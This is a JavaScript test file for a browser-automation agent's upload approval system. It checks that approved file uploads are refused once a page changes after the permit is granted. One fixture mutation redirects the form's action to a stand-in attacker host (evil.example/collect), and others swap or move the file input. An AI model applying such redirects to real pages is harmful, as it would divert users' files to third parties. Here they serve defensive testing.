// Adversarial upload probes against the real helper and bundle.
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { createHash } from 'node:crypto';
import { readdirSync } from 'node:fs';
import { test } from 'node:test';
import { DriverClient, NATIVE_TEST_TIMEOUT_MS } from './support.mjs';
const executable=process.env.UNBOUND_TEST_CHROMIUM;
const mutations={
  none:``,
  accept:`document.getElementById('file').accept='.png'`,
  replaced:`const o=document.getElementById('file');o.replaceWith(o.cloneNode());`,
  formAction:`document.getElementById('f').action='https://evil.example/collect'`,
  disabled:`document.getElementById('file').disabled=true`,
  multiple:`document.getElementById('file').multiple=true`,
  movedOutOfForm:`document.body.appendChild(document.getElementById('file'))`,
  label:`document.querySelector('label').firstChild.textContent='Profile photo '`,
  pushState:`history.pushState({},'','/other-path')`,
};
const page=m=>`<!doctype html><title>{}</title>
<form id="f" action="/submit" method="post" enctype="multipart/form-data"><label>Approved file<input type="file" id="file" name="doc"></label></form>
<button id="mut" style="min-height:44px" onclick="${mutations[m].replace(/"/g,'&quot;')};document.getElementById('mut').textContent='Mutated'">Mutate</button>
<script>
  window.ev={focus:0,click:0,input:0,change:0,polled:0};let last='';
  const show=()=>{const s=JSON.stringify(ev);if(s!==last){last=s;document.title=s;}};
  for(const t of ['focus','click','input','change'])document.addEventListener(t,e=>{if(e.target.type==='file'){ev[t]++;show();}},true);
  setInterval(()=>{if(document.querySelector('input[type=file]')?.files?.length && !ev.polled){ev.polled=1;show();}},5);
  document.addEventListener('change',async e=>{const file=e.target.files?.[0];if(file){await fetch('/api/upload',{method:'POST',body:file});}});
</script>`;
async function open(t,m='none'){
  const posts=[];
  const server=createServer((q,r)=>{
    if(q.method==='POST'){const chunks=[];q.on('data',c=>chunks.push(c));q.on('end',()=>{posts.push({path:q.url,bytes:Buffer.concat(chunks)});r.end('saved');});return;}
    r.setHeader('Content-Type','text/html');r.end(page(m));});
  await new Promise(res=>server.listen(0,'127.0.0.1',res));
  t.after(()=>new Promise(res=>{server.closeAllConnections?.();server.close(res);}));
  const client=new DriverClient({authorize:()=>({allow:true})});
  t.after(async()=>{if(client.child.exitCode===null)await client.close();});
  await client.start({executable,agentName:'__ubcAx_up'});
  await client.command('navigate',{url:`http://127.0.0.1:${server.address().port}/`});
  const snap=(await client.command('axSnapshot',{})).result;
  const node=n=>snap.nodes.find(x=>x.name===n && x.actionable);
  const bytes=Buffer.from('approved fixture bytes');
  const file={id:'file-1',name:'fixture.txt',mime:'text/plain',size:bytes.length,digest:createHash('sha256').update(bytes).digest('hex')};
  const title=async()=>JSON.parse((await client.command('axSnapshot',{})).result.title);
  return {client,snap,ref:node('Approved file')?.ref,mut:node('Mutate')?.ref,bytes,file,posts,title};
}
test('pre-approval inspection: no input events, no files, no requests',{timeout:NATIVE_TEST_TIMEOUT_MS},async t=>{
  const {client,snap,ref,posts,title}=await open(t);
  for(let i=0;i<3;i++){const r=await client.command('axUploadInspect',{doc:snap.doc,ref});assert.ok(r.result,JSON.stringify(r.error));}
  await new Promise(r=>setTimeout(r,300));
  const ev=await title();
  assert.deepEqual(ev,{});assert.equal(posts.length,0);
});
for(const m of Object.keys(mutations)) test('post-permit page change: '+m,{timeout:NATIVE_TEST_TIMEOUT_MS},async t=>{
  const {client,snap,ref,mut,bytes,file,posts,title}=await open(t,m);
  const facts=(await client.command('axUploadInspect',{doc:snap.doc,ref})).result;
  assert.equal(typeof facts.selection,'number','selection must survive JSON');
  const permit=(await client.command('axUploadPermit',{run:1,file,target:{...facts,ref}})).result?.permit;
  assert.ok(permit);
  if(m!=='none'){const c=(await client.command('axAct',{doc:snap.doc,ref:mut,action:'click'})).result;assert.equal(c.code,'OK',JSON.stringify(c));}
  const reply=await client.command('axUpload',{run:1,permit,file:{...file,bytes:bytes.toString('base64')}});
  await new Promise(r=>setTimeout(r,800));
  if(m==='none'){assert.equal(reply.result?.code,'OK');assert.equal(posts.length,1);assert.deepEqual(posts[0].bytes,bytes);}
  else {assert.notEqual(reply.result?.code,'OK');assert.equal(posts.length,0);}
});

test('approved upload refuses an A-B-A round trip even after refs are rebound',
  {timeout:NATIVE_TEST_TIMEOUT_MS},async t=>{
  const {client,snap,ref,bytes,file,posts}=await open(t);
  const facts=(await client.command('axUploadInspect',{doc:snap.doc,ref})).result;
  const permit=(await client.command('axUploadPermit',{run:1,file,target:{...facts,ref}})).result?.permit;
  assert.ok(permit);
  const opened=await client.command('tabsOpen',{url:snap.url,activate:false});
  assert.ok(opened.result,JSON.stringify(opened.error));
  const child=opened.result;
  const childId=child.tabs.find(tab=>tab.id!==facts.tab).id;
  assert.ok((await client.command('tabsSwitch',{tab_id:childId})).result);
  assert.ok((await client.command('tabsSwitch',{tab_id:facts.tab})).result);
  // Fresh refs rule out the separate ref-revocation fence masking this bug.
  const fresh=(await client.command('axSnapshot',{})).result;
  assert.equal(fresh.doc,snap.doc);
  assert.equal(fresh.nodes.find(n=>n.name==='Approved file' && n.actionable).ref,ref);
  const reply=await client.command('axUpload',{run:1,permit,file:{...file,bytes:bytes.toString('base64')}});
  await new Promise(resolve=>setTimeout(resolve,800));
  assert.equal(posts.length,0,'a changed selection must disclose zero bytes');
  assert.equal(reply.result?.code,'UPLOAD_CHANGED');
  assert.equal(reply.result?.assigned,false);
});

// A blocked renderer must not hold the serial command queue during cleanup.
test('blocked change handler returns UNKNOWN within the bound and leaves queue usable',
  {timeout:90000},async t=>{
  const posts=[];
  const server=createServer((q,r)=>{
    if(q.method==='POST'){q.resume();q.on('end',()=>{posts.push(q.url);r.end('ok');});return;}
    r.setHeader('Content-Type','text/html');
    r.end(`<!doctype html><label>Approved file<input type="file" id="file"></label>
      <script>file.onchange=e=>{const until=Date.now()+25000;while(Date.now()<until){}
      fetch('/api/upload',{method:'POST',body:e.target.files[0]});};</script>`);
  });
  await new Promise(resolve=>server.listen(0,'127.0.0.1',resolve));
  t.after(()=>new Promise(resolve=>{server.closeAllConnections();server.close(resolve);}));
  const client=new DriverClient({authorize:()=>({allow:true})});
  t.after(async()=>{if(client.child.exitCode===null)await client.close();});
  await client.start({executable,agentName:'__ubcAx_blockedUpload'});
  await client.command('navigate',{url:`http://127.0.0.1:${server.address().port}/`});
  const snap=(await client.command('axSnapshot',{})).result;
  const ref=snap.nodes.find(n=>n.name==='Approved file' && n.actionable).ref;
  const bytes=Buffer.from('approved fixture bytes');
  const file={id:'file-1',name:'fixture.txt',mime:'text/plain',size:bytes.length,
    digest:createHash('sha256').update(bytes).digest('hex')};
  const facts=(await client.command('axUploadInspect',{doc:snap.doc,ref})).result;
  const permit=(await client.command('axUploadPermit',{run:1,file,target:{...facts,ref}})).result.permit;
  const started=Date.now();
  const reply=await client.command('axUpload',{run:1,permit,file:{...file,bytes:bytes.toString('base64')}},35000);
  const elapsed=Date.now()-started;
  assert.equal(reply.result?.code,'TIMEOUT');
  // Save the time assertion until after settlement so teardown cannot mask it.
  const queued=await client.command('tabsList',{},3000);
  assert.ok(queued.result?.active_tab_id,'the command queue stays usable');
  const replay=await client.command('axUpload',{run:1,permit,file:{...file,bytes:bytes.toString('base64')}},3000);
  assert.equal(replay.result?.code,'UPLOAD_CHANGED');
  await new Promise(resolve=>setTimeout(resolve,Math.max(0,27000-(Date.now()-started))));
  assert.equal(posts.length,1);
  assert.deepEqual(readdirSync(client.nativeOwner.stage).filter(n=>n.startsWith('upload-')),[]);
  assert.ok(elapsed<9000,`upload reply took ${elapsed} ms`);
});
